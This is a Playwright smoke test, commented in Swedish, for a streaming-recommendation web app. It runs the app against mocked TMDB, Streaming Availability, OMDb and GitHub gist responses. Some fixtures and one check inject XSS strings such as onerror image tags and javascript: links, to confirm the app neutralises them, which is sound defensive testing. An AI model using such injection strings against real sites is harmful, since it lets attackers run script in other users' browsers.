"""Röktest av index.html med påhittad data (inga riktiga API-anrop).
Kör: python3 tests/smoke_test.py [sökväg till chrome]
Kräver: pip install playwright (använder installerad Chrome/Chromium)."""
import json, re, sys, pathlib, shutil, time, urllib.parse
import http.server, threading, functools
ROOT = pathlib.Path(__file__).resolve().parent.parent
class _Quiet(http.server.SimpleHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_GET(self):
        if self.path.startswith("/haenger"):   # svarshuvuden direkt, men innehållet slutar komma mitt i
            self.send_response(200); self.send_header("Content-Type", "application/json"); self.send_header("Content-Length", "100")
            self.end_headers(); self.wfile.write(b'{"a":'); self.wfile.flush()
            try: time.sleep(3)
            except Exception: pass
            return
        return super().do_GET()
_srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), functools.partial(_Quiet, directory=str(ROOT)))
threading.Thread(target=_srv.serve_forever, daemon=True).start()
INDEX = f"http://127.0.0.1:{_srv.server_address[1]}/index.html"
CHROME = sys.argv[1] if len(sys.argv) > 1 else (shutil.which("google-chrome") or shutil.which("chromium") or shutil.which("chromium-browser"))

def mk(i):
    return {"id":i,"title":f"Film {i}","name":f"Serie {i}","poster_path":"/p.jpg","backdrop_path":"/b.jpg",
            "release_date":"2024-01-01","first_air_date":"2024-01-01","vote_average":7.5,"vote_count":500,"overview":"x","original_language":"en"}
def sa_show(i, t="movie"):
    return {"showType":t,"tmdbId":f"{'movie' if t=='movie' else 'tv'}/{i}","imdbId":f"tt{i}","title":f"SA {i}","overview":"o",
            "releaseYear":2024,"rating":80,"imageSet":{"verticalPoster":{"w360":"https://image.tmdb.org/p.jpg"}},
            "streamingOptions":{"se":[{"service":{"id":"netflix"},"type":"subscription","link":f"https://www.netflix.com/title/{i}"}]}}
gist = {"content": None}
HH_CODE = "abcdef0123456789abcdef0123456789"
HH_BAD = "0123456789abcdef0123456789abcdef"   # en hushållslista som inte går att läsa
calls = []
tmdb_urls = []

def credit(i, kind, date, role, **kw):   # som TMDB: film har title/release_date, serie name/first_air_date
    d = mk(i); d.pop("name" if kind == "movie" else "title"); d.pop("first_air_date" if kind == "movie" else "release_date")
    d["release_date" if kind == "movie" else "first_air_date"] = date
    return dict(d, media_type=kind, character=role, **kw)

def tmdb(route):
    u = route.request.url
    if "image.tmdb.org" in u: return route.fulfill(status=200, body=b"", content_type="image/jpeg")
    path = re.sub(r"\?.*","",u.split("/3",1)[1]); calls.append(path); tmdb_urls.append(u)
    if path.startswith("/watch/providers/"): body={"results":[{"provider_id":8,"provider_name":"Netflix"},{"provider_id":76,"provider_name":"Viaplay"}]}
    elif re.match(r"^/person/(56|57)$", path):   # många roller: tjänsterna ska slås upp lite i taget
        body={"name":"Många Roller","combined_credits":{"cast":[credit(i, "movie", f"20{24 - (i - 3000)//12:02d}-01-{1 + (i - 3000)%12:02d}", "Roll")
            for i in range(3000, 3080)]}}
    elif re.match(r"^/person/\d+/combined_credits$", path):   # bevakningen av följda personer
        body={"cast":[credit(730, "movie", "2015-03-01", "Lisa"), credit(731, "tv", "2023-09-10", "Eva"), credit(732, "movie", "2019-11-20", "Mia")],
              "crew":[dict(credit(737, "movie", "2020-02-02", ""), job="Director")]}
    elif re.match(r"^/person/\d+$", path):
        fut = time.strftime("%Y-%m-%d", time.localtime(time.time()+86400*60))
        body={"name":"Anna Skådis","birthday":"1980-05-01","profile_path":"/a.jpg","combined_credits":{"cast":[
            credit(730, "movie", "2015-03-01", "Lisa"),
            credit(731, "tv", "2023-09-10", "Eva"),
            credit(731, "tv", "2023-09-10", "Eva (röst)"),   # samma serie två gånger
            credit(732, "movie", "2019-11-20", "Mia"),
            credit(733, "tv", "2024-01-01", "Self", genre_ids=[10767]),   # pratshow
            credit(734, "movie", "", "Ny roll"),   # utan datum: sist
            credit(735, "movie", "2021-06-01", "Herself"),
            credit(736, "movie", fut, "Kommande roll")],   # premiär om två månader: i Kommande
            "crew":[dict(credit(737, "movie", "2020-02-02", ""), job="Director"), dict(credit(737, "movie", "2020-02-02", ""), job="Screenplay"),
                    dict(credit(738, "movie", "2018-01-01", ""), job="Sound")]}}
    elif path == "/find/tt5875444":   # Dela: IMDb-länk
        body={"movie_results":[dict(mk(777), title="Delad film")],"tv_results":[]}
    elif path == "/search/multi" and "query=Slow+Horses" in u.replace("%20", "+"):   # Dela: en säker träff
        body={"results":[dict(mk(901), media_type="tv", name="Slow Horses", first_air_date="2022-04-01"),
                         dict(mk(902), media_type="movie", title="Slow Horses: Bakom kulisserna")]}
    elif path == "/search/multi" and "query=Fallout" in u:   # Dela: två lika träffar – man får välja själv
        body={"results":[dict(mk(903), media_type="tv", name="Fallout"), dict(mk(904), media_type="movie", title="Fallout")]}
    elif path == "/collection/645":   # 📚 Filmserie: tre utgivna i fel ordning och en kommande
        fut = time.strftime("%Y-%m-%d", time.localtime(time.time()+86400*90))
        body={"id":645,"name":"James Bond - samling","parts":[dict(mk(1003), title="Goldfinger", original_title="Goldfinger", release_date="1964-09-17"),
              dict(mk(1001), title="Agent 007 med rätt att döda", original_title="Dr. No", release_date="1962-10-05"),
              dict(mk(1002), title="Agent 007 ser rött", original_title="From Russia with Love", release_date="1963-10-10"),
              dict(mk(1004), title="Nästa Bond", original_title="Bond 26", release_date=fut)]}
    elif path == "/collection/2344":   # fel id: samlingen ska sökas upp på namn
        body={"id":2344,"name":"Något annat","parts":[dict(mk(1101), original_title="Fel film")]}
    elif path == "/search/collection" and "Matrix" in u:
        body={"results":[{"id":5551,"name":"Matrix-samlingen"}]}
    elif path == "/collection/5551":
        body={"id":5551,"name":"Matrix-samlingen","parts":[dict(mk(1201), original_title="The Matrix", release_date="1999-03-31")]}
    elif path == "/movie/1301":   # en sedd film ur en samling som inte finns bland de populära
        body={"id":1301,"title":"Film 1301","release_date":"2010-01-01","belongs_to_collection":{"id":6661,"name":"Shreks samling"}}
    elif path == "/search/movie" and "query=Vertigo" in u.replace("%20", "+"):   # topplistor: rätt titel väljs före första träffen
        body={"results":[dict(mk(1401), title="Vertigo 2", original_title="Vertigo 2", release_date="1960-01-01"),
                         dict(mk(1402), title="Studie i brott", original_title="Vertigo", release_date="1958-05-09")]}
    elif path == "/search/collection":
        body={"results":[{"id":7777,"name":"Alien-samlingen","poster_path":"/a.jpg"}]}
    elif path == "/search/keyword":
        q = urllib.parse.parse_qs(urllib.parse.urlparse(u).query).get("query", [""])[0]
        body={"results":[{"id":9000+len(q),"name":q}, {"id":1,"name":q+" party"}]}
    elif path.startswith("/search/"): body={"results":[dict(mk(i), media_type="movie") for i in range(300,306)]}
    elif path.startswith("/genre/"): body={"genres":[{"id":28,"name":"action"},{"id":35,"name":"komedi"}]}
    elif path.startswith("/discover/") and ("first_air_date.gte" in u or "primary_release_date.gte" in u):
        fut = time.strftime("%Y-%m-%d", time.localtime(time.time()+86400*40))
        body={"page":1,"total_pages":1,"results":[dict(mk(i), first_air_date=fut, release_date=fut) for i in range(950,953)]}
    elif path.startswith("/discover/tv") and "air_date.gte" in u:
        body={"page":1,"total_pages":1,"results":[mk(960)]}
    elif path.startswith("/discover/"): body={"page":1,"total_pages":3,"results":[mk(i) for i in range(100,110)]}
    elif path.startswith("/network/"): body={"name":{"213":"Netflix","2552":"Apple TV+"}.get(path.split("/")[2],"Annat")}
    elif path.startswith("/search/company"): body={"results":[{"id":178464,"name":"Netflix"}]}
    elif path == "/movie/741/watch/providers":   # bara hyra/köpa: kostar extra
        body={"results":{"SE":{"rent":[{"provider_name":"Amazon Video"},{"provider_name":"SF Anytime"}],"buy":[{"provider_name":"Amazon Video"}],
                               "flatrate":[{"provider_name":"C More"}]}}}
    elif path == "/movie/745/watch/providers":   # TMDB saknar svensk data (vanligt för helt nya titlar)
        body={"results":{}}
    elif path == "/movie/743/watch/providers":   # gratis med reklam
        body={"results":{"SE":{"ads":[{"provider_name":"Pluto TV"}],"free":[{"provider_name":"SVT Play"}]}}}
    elif path.endswith("/watch/providers"):
        n=int(path.split("/")[2]); body={"results":{"SE":{"flatrate":[{"provider_name":"Netflix" if n%2==0 else "Okänd"}]}}}
    elif path.endswith("/recommendations"):
        n=int(path.split("/")[2]); start = 420 if n == 703 else 400   # 703 ger egna förslag ("Eftersom du gillade")
        body={"results":[mk(i) for i in range(start,start+12)]}
        if n == 712: body={"results":[mk(i) for i in (440,440,441,441,442,443)]}   # TMDB kan ge samma förslag två gånger
        if n == 713: body={"results":[mk(i) for i in (451,453,455)]}   # bara titlar som inte finns på dina tjänster
    elif path == "/tv/990":   # 📋 Avsnitt: två säsonger (plus specialavsnitt som inte ska visas)
        body={"id":990,"name":"Avsnittsserie","last_episode_to_air":{"season_number":2,"episode_number":1},
              "seasons":[{"season_number":0,"episode_count":4,"name":"Special"},
              {"season_number":1,"episode_count":3,"name":"Säsong 1"},{"season_number":2,"episode_count":2,"name":"Säsong 2"}]}
    elif re.match(r"^/tv/990/season/[12]$", path):
        fut = time.strftime("%Y-%m-%d", time.localtime(time.time()+86400*10))
        body={"episodes":[{"episode_number":1,"name":"Pilot","air_date":"2024-01-01","runtime":50},{"episode_number":2,"name":"Två","air_date":"2024-01-08"},
              {"episode_number":3,"name":"Tre","air_date":"2024-01-15"}] if path.endswith("/1") else
              [{"episode_number":1,"name":"Ny säsong","air_date":"2025-01-01"},{"episode_number":2,"name":"Kommer snart","air_date":fut}]}
    elif path == "/collection/646":   # ✅ alla filmer finns på Netflix (jämna id:n)
        body={"id":646,"name":"Testserien","parts":[dict(mk(1102), title="Del 1", release_date="2001-01-01"), dict(mk(1104), title="Del 2", release_date="2003-01-01")]}
    elif re.match(r"^/tv/\d+$", path):
        fut = time.strftime("%Y-%m-%d", time.localtime(time.time()+86400*20))
        n=int(path.split("/")[2])
        body={"number_of_seasons":1+n%5,"overview":"Svensk","next_episode_to_air":{"episode_number":1,"season_number":4,"air_date":fut},"last_episode_to_air":{"season_number":3,"runtime":45},"credits":{"cast":[],"crew":[]},"videos":{"results":[]},
              "recommendations":{"results":[mk(i) for i in range(200,210)]},"external_ids":{"imdb_id":"tt999"}}
    elif re.match(r"^/movie/\d+$", path):
        n=int(path.split("/")[2])
        if n in (1001, 1002, 1003, 1726, 1724):   # med i en filmserie: detaljvyn länkar till den
            mcu = n in (1726, 1724)
            body={"id":n,"title":f"Film {n}","release_date":"2008-05-01" if mcu else "1964-09-17","poster_path":"/p.jpg","overview":"Svensk","credits":{"cast":[],"crew":[]},"videos":{"results":[]},
                  "belongs_to_collection":None if mcu else {"id":645,"name":"James Bond - samling"}}
            return route.fulfill(status=200, body=json.dumps(body), content_type="application/json")
        vids = [{"site":"YouTube","key":"trl715","type":"Trailer","official":True}] if n == 715 else []
        body={"runtime":(80,110,150)[n%3],"overview":"Svensk","imdb_id":"tt123","credits":{"cast":[{"id":55,"name":"Anna Skådis","character":"Lisa"}] if n == 717 else [],"crew":[{"id":55,"name":"Anna Skådis","job":"Director"}] if n == 717 else []},"videos":{"results":vids},
              "recommendations":{"results":[mk(i) for i in range(200,210)]}}
    else: body={}
    route.fulfill(status=200, body=json.dumps(body), content_type="application/json")

def sa(route):
    u = route.request.url; calls.append(u)
    if "/shows/top" in u: body=[sa_show(i) for i in range(500,510)]
    elif "change_type=upcoming" in u:
        now=int(time.time())
        if "item_type=season" in u:
            body={"changes":[{"showId":"s9","service":{"id":"netflix"},"season":2,"timestamp":now+86400*5}],"shows":{"s9":sa_show(901,"series")},"hasMore":False}
        else:
            body={"changes":[{"showId":"s7","service":{"id":"netflix"},"timestamp":now+86400*2},{"showId":"s8","service":{"id":"hbo"}}],
                  "shows":{"s7":sa_show(700),"s8":sa_show(800)},"hasMore":False}
    elif "change_type=expiring" in u:
        now=int(time.time())
        body={"changes":[{"showId":"s1","service":{"id":"netflix"},"timestamp":now+86400*3,"link":"https://www.netflix.com/title/600"},
                         {"showId":"s2","service":{"id":"netflix"}}],
              "shows":{"s1":sa_show(600),"s2":sa_show(601)},"hasMore":False}
    elif "/changes" in u: body={"changes":[],"shows":{},"hasMore":False}
    elif re.search(r"/shows/tv(/|%2F)99[02]", u):   # ▶ rätt avsnitt: länkar per avsnitt (säsonger/avsnitt saknar nummer)
        sid = "990" if "990" in u else "992"
        opt = lambda link: {"se":[{"service":{"id":"netflix"},"type":"subscription","link":link,"videoLink":link},
                                  {"service":{"id":"netflix"},"type":"rent","link":"https://fel.example/hyra"}]}
        eps_ = lambda s, n: [{"itemType":"episode","title":f"Ep {k}","streamingOptions":opt(f"https://www.netflix.com/watch/{sid}{s}{k}")} for k in range(1, n+1)]
        body={"itemType":"show","showType":"series","streamingOptions":{"se":[{"service":{"id":"netflix"},"type":"subscription","link":f"https://www.netflix.com/title/{sid}"}]},
              "seasons":[{"itemType":"season","title":"Specials","episodes":eps_(0, 4)},
                         {"itemType":"season","title":"Season 1","episodes":eps_(1, 3 if sid == "990" else 2)},
                         {"itemType":"season","title":"Säsong 2","episodes":eps_(2, 1)}]}
    else: body={}
    route.fulfill(status=200, body=json.dumps(body), content_type="application/json", headers={"access-control-allow-origin":"*"})

omdb_calls = []
def omdb(route):
    omdb_calls.append(route.request.url)
    if "i=ttmissing" in route.request.url:   # OMDb känner inte till titeln (vanligt för helt nya titlar)
        return route.fulfill(status=200, body=json.dumps({"Response":"False","Error":"Movie not found!"}),
                             content_type="application/json", headers={"access-control-allow-origin":"*"})
    route.fulfill(status=200, body=json.dumps({"Response":"True","imdbRating":"7.9","Metascore":"81","Ratings":[{"Source":"Rotten Tomatoes","Value":"92%"}]}),
                  content_type="application/json", headers={"access-control-allow-origin":"*"})

def github(route):
    r = route.request; m = r.method
    if m == "OPTIONS": return route.fulfill(status=204, headers={"access-control-allow-origin":"*","access-control-allow-headers":"*","access-control-allow-methods":"*"})
    h={"access-control-allow-origin":"*"}
    if HH_BAD in r.url:
        body={"files":{"nytt-att-se.json":{"truncated":False,"content":'{"v":1,"marks":{"movie/1":'}}}
    elif HH_CODE in r.url:
        body={"files":{"nytt-att-se.json":{"truncated":False,"content":json.dumps({"v":1,"marks":{
            "movie/705":{"status":"want","t":5,"item":{"show":{"showType":"movie","tmdbId":"movie/705","title":"Båda vill se","imageSet":{}},"added":{},"links":{}}},
            "movie/706":{"status":"want","t":6,"item":{"show":{"showType":"movie","tmdbId":"movie/706","title":"Anna vill se","imageSet":{}},"added":{"hbo":0},"links":{"hbo":"https://play.max.com/x"}}},
            "movie/711":{"status":"want","t":8,"item":{"show":{"showType":"movie","tmdbId":"movie/711","title":"Elak gist","runtime":"<img src=x onerror=\"window.__xss=1\">",
                "seasonCount":"<b>x</b>","cast":"inte en lista","imageSet":{"verticalPoster":{"w360":"javascript:alert(1)"}}},"added":{"netflix":"<i>"},"links":{"netflix":"javascript:alert(1)"}}},
            "movie/707":{"status":"seen","rating":"down","t":7,"item":{"show":{"showType":"movie","tmdbId":"movie/707","title":"Anna har sett","imageSet":{}},"added":{},"links":{}}}}})}}}
    elif r.url.endswith("/gists?per_page=100&page=1"): body=[{"id":"g1","files":{"nytt-att-se.json":{}}}] if gist["content"] else []
    elif m == "POST" or m == "PATCH":
        gist["content"] = json.loads(r.post_data)["files"]["nytt-att-se.json"]["content"]; body={"id":"g1"}
    else: body={"files":{"nytt-att-se.json":{"content":gist["content"],"truncated":False}}}
    route.fulfill(status=200, body=json.dumps(body), content_type="application/json", headers=h)

errs = []
def check(cond, msg):
    print(("OK   " if cond else "FEL  ") + msg)
    if not cond: errs.append(msg)

with sync_playwright() if False else __import__("playwright.sync_api", fromlist=["sync_playwright"]).sync_playwright() as p:
    b = p.chromium.launch(executable_path=CHROME, args=["--no-sandbox", "--no-proxy-server"])
    ctx = b.new_context(viewport={"width":400,"height":850})
    ctx.route(re.compile(r"https://(api|image)\.themoviedb\.org/.*"), tmdb)
    ctx.route(re.compile(r"https://streaming-availability\.p\.rapidapi\.com/.*"), sa)
    ctx.route(re.compile(r"https://www\.omdbapi\.com/.*"), omdb)
    ctx.route(re.compile(r"https://api\.github\.com/.*"), github)
    pg = ctx.new_page(); pg.on("pageerror", lambda e: errs.append("JS: "+str(e)))
    pg.goto(INDEX)
    want_item = {"show":{"showType":"movie","tmdbId":"movie/700","title":"Bevakad film","imageSet":{}},"added":{},"links":{},"search":True}
    seen_series = {"show":{"showType":"series","tmdbId":"tv/800","title":"Sedd serie","imageSet":{}},"added":{"netflix":0},"links":{},"search":True}
    pg.evaluate("""([w,s]) => {
      localStorage.setItem('cfg2', JSON.stringify({tmdbKey:'abc',saKey:'k',source:'tmdb',services:['netflix','viaplay'],langs:['en'],langOn:true,minYear:2020,yearOn:false,omdbKey:'o',ghToken:'t'}));
      localStorage.setItem('migr2025','true');
      localStorage.setItem('marks', JSON.stringify({'movie/700':{status:'want',t:1,item:w},'tv/800':{status:'seen',t:2,item:s,seasons:2}}));
    }""", [want_item, seen_series])
    pg.reload(); pg.wait_for_timeout(3000)

    check(pg.locator("#bellBadge").inner_text() == str(pg.locator("#alerts .alert").count()), "klockan visar antal larm")
    check(pg.locator("#alerts .alert").count() >= 2, f"bevakning visar larm ({pg.locator('#alerts .alert').count()} st): " + " | ".join(pg.locator('#alerts .atxt').all_inner_texts()))
    check(pg.locator("#forYou .item").count() > 0, f"För dig-raden har {pg.locator('#forYou .item').count()} titlar")
    check(gist["content"] is not None and "movie/700" in gist["content"], "synk skapade gist med markeringarna")

    pg.click("#btnFilter"); pg.wait_for_timeout(200)
    check(pg.locator("#fSvcs input").count() == 2, "filterrutan visar tjänsterna")
    pg.click("#fClose")
    pg.click("[data-tab='disc']"); pg.click("#discTabs [data-disc='tips']"); pg.wait_for_timeout(400); pg.click("[data-genre='35']"); pg.wait_for_timeout(800)
    check(pg.locator("#tipsResults .item").count() > 0, "tips efter genre")
    check(pg.locator("#tipsThemes [data-theme]").count() >= 10, "temaraden visas i tips")
    check(pg.evaluate("orderedThemes(new Date(2026,11,10))[0].key") == "jul" and pg.evaluate("orderedThemes(new Date(2026,9,10))[0].key") == "halloween"
          and pg.evaluate("themeInSeason(THEMES.find(t=>t.key==='nyar'), new Date(2027,0,1))"), "rätt tema lyfts fram efter säsong")
    n0 = len(tmdb_urls)
    pg.click("[data-theme='halloween']"); pg.wait_for_timeout(800)
    check(any("/discover/" in x and "with_keywords=9009" in x for x in tmdb_urls[n0:]), "tema-sökningen skickar nyckelordet")
    check(pg.locator("#tipsResults .item").count() > 0 and pg.locator("[data-theme='halloween'].on").count() == 1
          and pg.locator("#tipsGenres .on").count() == 0, "tips efter tema (Halloween)")
    check(pg.evaluate("tips.theme") == "halloween" and pg.evaluate("kwIds.halloween") == 9009, "temat använder TMDB-nyckelordet")
    pg.click("[data-genre='35']"); pg.wait_for_timeout(800)
    check(pg.evaluate("tips.theme") is None and pg.locator("#tipsThemes .on").count() == 0, "genre avmarkerar temat")
    rows = pg.evaluate("['tipsThemes','tipsGenres'].map(id => { const r = $(id), b = [...r.querySelectorAll('button')]; return new Set(b.map(x => x.offsetTop)).size; })")
    check(rows == [1, 1], f"tema och genre ligger på var sin rad som går att svepa ({rows})")
    check(pg.locator("[data-theme='sport']").count() == 1, "temat Sport finns")
    # Veckokontroll 14/12: genre- och sorteringsknapparna säger om de är valda, och ett gammalt sparat tema stoppar inte årstidens tema.
    ap = pg.evaluate("""() => [document.querySelector("#tipsGenres [data-genre='35']").getAttribute('aria-pressed'),
        document.querySelector("#tipsGenres [data-genre='28']").getAttribute('aria-pressed'),
        document.querySelector(`#tipsSort [data-tsort='${tips.sort}']`).getAttribute('aria-pressed'), $('tipsSort').getAttribute('role')]""")
    check(ap == ["true", "false", "true", "group"], f"tips: valda genre- och sorteringsknappar har aria-pressed ({ap})")
    old = pg.evaluate("""async () => { const s = { ...tips }; tips.theme = 'fotboll'; tips.genre = null;
        const real = orderedThemes; orderedThemes = () => real(new Date(2026, 11, 10));
        try{ await openTips(); return tips.theme; } finally{ orderedThemes = real; Object.assign(tips, s); drawTipsSelection(); } }""")
    check(old == "jul", f"tips: ett borttaget tema (Fotboll) ersätts av årstidens tema ({old})")
    km = pg.evaluate("""async () => { const real = tmdbGet; let n = 0;
        tmdbGet = async (p, q) => { if (p === '/search/keyword'){ n++; return { results:[] }; } return real(p, q); };
        try{ const a = await keywordId('finns inte'), b = await keywordId('finns inte');
             kwMiss['finns inte'] = Date.now() - 31*864e5; await keywordId('finns inte');
             return [a, b, n]; } finally{ tmdbGet = real; delete kwIds['finns inte']; delete kwMiss['finns inte']; } }""")
    check(km == [None, None, 2], f"tips: nyckelord som saknas provas igen efter 30 dagar, inte vid varje tryck ({km})")
    pg.evaluate("tips.theme='brollop'; tips.genre=null; drawTipsSelection()")
    check(pg.evaluate("(() => { const r = $('tipsThemes'), b = r.querySelector('.on'); return b.offsetLeft + b.offsetWidth <= r.scrollLeft + r.clientWidth; })()"), "valt tema längst bort skrollas fram")
    pg.screenshot(path="/tmp/tips.png")
    pg.click("[data-genre='35']"); pg.wait_for_timeout(800)
    pg.locator("#tipsResults .item").first.click(); pg.wait_for_timeout(1000)
    check(pg.locator("#similar .item").count() > 0, "liknande titlar i detaljvyn")
    check("IMDb 7.9" in pg.locator("#ratings").inner_text(), "betyg: " + pg.locator("#ratings").inner_text())
    pg.evaluate("closeSheets()")

    pg.click("#discTabs [data-disc='top']"); pg.wait_for_timeout(1000)
    check(pg.locator("#topResults .item").count() == 10 and pg.locator("#topResults .rank").first.inner_text() == "1", "topplista Netflix (Streaming Availability)")
    pg.click("[data-dsvc='viaplay']"); pg.wait_for_timeout(800)
    check(pg.locator("#topResults .item").count() > 0 and "TMDB" in pg.locator("#topNote").inner_text(), "topplista Viaplay (TMDB-reserv)")

    pg.click("#discTabs [data-disc='soon']"); pg.wait_for_timeout(800)
    check(pg.locator("#soonResults .item").count() == 2, "försvinner snart: " + " | ".join(pg.locator('#soonResults h3').all_inner_texts()))
    pg.locator("#soonResults .item").first.click(); pg.wait_for_timeout(500)
    check("Försvinner från Netflix" in pg.locator("#detailBody").inner_text(), "detaljvyn visar när titeln försvinner")
    pg.evaluate("closeSheets()")

    pg.click("#discTabs [data-disc='up']"); pg.wait_for_timeout(800)
    n = pg.locator("#upResults .item").count(); txt = pg.locator("#upResults").inner_text()
    check(n >= 6 and "Säsong 2" in txt and "Säsong 4" in txt and "Film 950" in txt,
          f"kommande ({n} titlar): " + " | ".join(pg.locator('#upResults h3').all_inner_texts()))
    pg.click("#typeChips [data-type='series']"); pg.wait_for_timeout(300)
    check(0 < pg.locator("#upResults .item").count() < n, "kommande: filter på serier")
    pg.click("#typeChips [data-type='all']")

    # Dagslistor sparas: ny sidladdning ska inte hämta topplista/kommande igen.
    before = sum(1 for c in calls if "/shows/top" in c or "change_type=upcoming" in c)
    pg.reload(); pg.wait_for_timeout(1500)
    pg.click("[data-tab='disc']"); pg.click("#discTabs [data-disc='top']"); pg.wait_for_timeout(600)
    pg.click("#discTabs [data-disc='up']"); pg.wait_for_timeout(600)
    after = sum(1 for c in calls if "/shows/top" in c or "change_type=upcoming" in c)
    check(after == before and pg.locator("#upResults .item").count() > 0, f"dagslistor hämtas inte igen ({before} → {after} anrop)")
    check("Hämtad" in pg.locator("#upNote").inner_text(), "fotnot visar när listan hämtades")

    pg.click("[data-tab='lists']"); pg.wait_for_timeout(200)
    check(pg.locator("#listGrid .item").count() == 1, "Mina listor: Vill se")
    pg.click("#listTabs [data-list='seen']")
    check(pg.locator("#listGrid .item").count() == 1, "Mina listor: Sett")

    pg.click("[data-tab='search']"); pg.fill("#q", "film"); pg.wait_for_timeout(1200)
    check(pg.locator("#searchResults .item").count() > 0, "sök")
    # Ångra en markering -> sparas som borttagen och synkas
    pg.evaluate("closeSearch()")
    pg.evaluate("setMark('tmdb:movie/700', {show:{tmdbId:'movie/700'}}, 'want')"); pg.wait_for_timeout(5500)
    check('"movie/700":{"status":null' in (gist["content"] or ""), "ångrad markering synkas")
    pg.evaluate("closeSheets()"); pg.click("#btnSettings"); pg.click("#openChangelog"); pg.wait_for_timeout(500)
    check(pg.locator("#changelogBody .cl").count() > 0, f"ändringsloggen visar {pg.locator('#changelogBody .cl').count()} poster")
    pg.evaluate("closeSheets()")

    # Länkar och tjänstnycklar från API/gist får inte kunna köra skript.
    pg.evaluate("""() => openDetail('x', { show:{ showType:'movie', tmdbId:'movie/991', title:'Elak', imageSet:{}, releaseYear:'2020<img src=x onerror=window.__xss=1>' },
        added:{ netflix:0, 'z"><img src=x onerror=window.__xss=1>':0 }, links:{ netflix:'javascript:window.__xss=1', 'z"><img src=x onerror=window.__xss=1>':'https://a.se' }, approx:{} })""")
    pg.wait_for_timeout(500)
    check(pg.locator("#detailBody a[href^='javascript']").count() == 0 and pg.evaluate("window.__xss") is None
          and pg.locator("#detailBody img[src='x']").count() == 0, "detaljvyn släpper inte igenom javascript:-länkar eller HTML i tjänstnycklar")
    pg.evaluate("closeSheets()")

    # Samtidiga hämtningar av samma dagslista delas.
    n = pg.evaluate("""async () => { let n = 0; const f = () => new Promise(r => setTimeout(() => { n++; r({ items:[] }); }, 50));
        await Promise.all([daily('test|x', f, true), daily('test|x', f, true)]); return n; }""")
    check(n == 1, f"samtidiga hämtningar av en dagslista görs en gång ({n})")
    check(pg.evaluate("!freshToday({ day:dayKey(), partial:true, t:Date.now() - 2*36e5 }) && freshToday({ day:dayKey(), partial:true, t:Date.now() })"),
          "reservlista räknas som färsk bara en timme")

    # ⭐ på en titel från Kommande som inte kommit ut: bevakningen ska se den som otillgänglig.
    svcs = pg.evaluate("""() => { setMark('x', { show:{ showType:'movie', tmdbId:'movie/990', title:'Kommer snart', imageSet:{} },
        added:{ netflix:0 }, links:{}, approx:{}, notYet:true, ts:Date.now()/1000 + 86400 }, 'want'); return marks['movie/990'].svcs; }""")
    check(svcs == [], f"Vill se från Kommande bevakas tills titeln kommer ({svcs})")

    # Sett med betyg: 👍/sådär/👎 sparas, visas på kortet, och 👎 ger ingen säsongsbevakning.
    pg.evaluate("closeSheets()")
    pg.evaluate("""() => openDetail('tmdb:movie/702', { show:{ showType:'movie', tmdbId:'movie/702', title:'Betygsatt', imageSet:{} }, added:{}, links:{}, approx:{}, search:true })""")
    pg.wait_for_timeout(300)
    pg.click("#detailBody [data-mark='seen']"); pg.wait_for_timeout(200)
    check(pg.locator("#rate.open [data-rate]").count() == 4, "Sett öppnar betygsvalet (3 tummar + utan betyg)")
    pg.click("#rate [data-rate='up']"); pg.wait_for_timeout(200)
    check(pg.evaluate("marks['movie/702'].status === 'seen' && marks['movie/702'].rating === 'up'"), "👍 sparas på titeln")
    check(pg.locator("#detail.open").count() == 1 and pg.locator("#rate.open").count() == 0
          and "👍" in pg.locator("#detailBody [data-mark='seen'].on").inner_text(), "detaljvyn ligger kvar efter betyget och visar 👍")
    check(pg.evaluate("card('tmdb:movie/702', marks['movie/702'].item).querySelector('.flag').textContent") == "👍", "kortet visar 👍")
    pg.evaluate("askRating('tmdb:movie/702', marks['movie/702'].item, () => {})"); pg.wait_for_timeout(100)
    check(pg.locator("#rate [data-rate='up'].on").count() == 1 and pg.locator("#rateUnseen").count() == 1, "betygsvalet visar nuvarande betyg och Markera som osedd")
    pg.click("#rate [data-rate='mid']"); pg.wait_for_timeout(100)
    check(pg.evaluate("marks['movie/702'].status === 'seen' && marks['movie/702'].rating === 'mid'"), "byta betyg ångrar inte markeringen")
    pg.evaluate("askRating('tmdb:movie/702', marks['movie/702'].item, () => {})"); pg.wait_for_timeout(100)
    pg.click("#rate [data-rate='']"); pg.wait_for_timeout(100)
    check(pg.evaluate("marks['movie/702'].status === 'seen' && !marks['movie/702'].rating"), "Ta bort betyget behåller Sett")
    pg.evaluate("askRating('tmdb:movie/702', marks['movie/702'].item, () => {})"); pg.click("#rateUnseen"); pg.wait_for_timeout(100)
    check(pg.evaluate("marks['movie/702'].status === null"), "Markera som osedd tar bort markeringen")
    pg.evaluate("setMark('x', { show:{ showType:'series', tmdbId:'tv/801', title:'Dålig serie', imageSet:{} }, added:{}, links:{} }, 'seen', 'down'); marks['tv/801'].seasons = 1")
    pg.evaluate("watchBusy = false; runWatch(true)"); pg.wait_for_timeout(1500)
    check("/tv/801" not in calls and "/tv/800" in calls, "👎-serie bevakas inte för nya säsonger (sedd serie utan betyg gör det)")

    # En ändring under pågående synk körs när synken är klar.
    check(pg.evaluate("() => { syncBusy = true; syncNow(); const r = syncAgain; syncBusy = false; syncAgain = false; return r; }"),
          "ändring under pågående synk köas")
    # Bakåt/Escape stänger bara den översta rutan.
    pg.evaluate("closeSheets()")
    pg.evaluate("""() => { const it = { show:{ showType:'movie', tmdbId:'movie/704', title:'Stapel', imageSet:{} }, added:{}, links:{}, approx:{}, search:true };
        openDetail('tmdb:movie/704', it); askRating('tmdb:movie/704', it, () => {}); }""")
    pg.wait_for_timeout(100)
    pg.evaluate("__tvBack()"); pg.wait_for_timeout(50)
    check(pg.locator("#rate.open").count() == 0 and pg.locator("#detail.open").count() == 1, "bakåt stänger bara betygsrutan, inte detaljvyn")
    check(pg.locator("#detail .panel[role='dialog'][aria-modal='true']").count() == 1, "rutorna är dialoger för skärmläsare")
    check(pg.evaluate("document.querySelector('main').inert && document.querySelector('#tabbar').inert && !document.querySelector('#detail').inert"),
          "sidan bakom en öppen ruta är inert")
    pg.evaluate("askRating('tmdb:movie/704', { show:{ showType:'movie', tmdbId:'movie/704', title:'Stapel', imageSet:{} }, added:{}, links:{}, approx:{} }, () => {})")
    pg.wait_for_timeout(80)
    for _ in range(12): pg.keyboard.press("Tab")
    check(pg.evaluate("document.querySelector('#rate').contains(document.activeElement) && document.querySelector('#detail').inert"),
          "Tab stannar i den översta rutan")
    pg.keyboard.press("Escape"); pg.wait_for_timeout(50)
    pg.keyboard.press("Escape"); pg.wait_for_timeout(50)
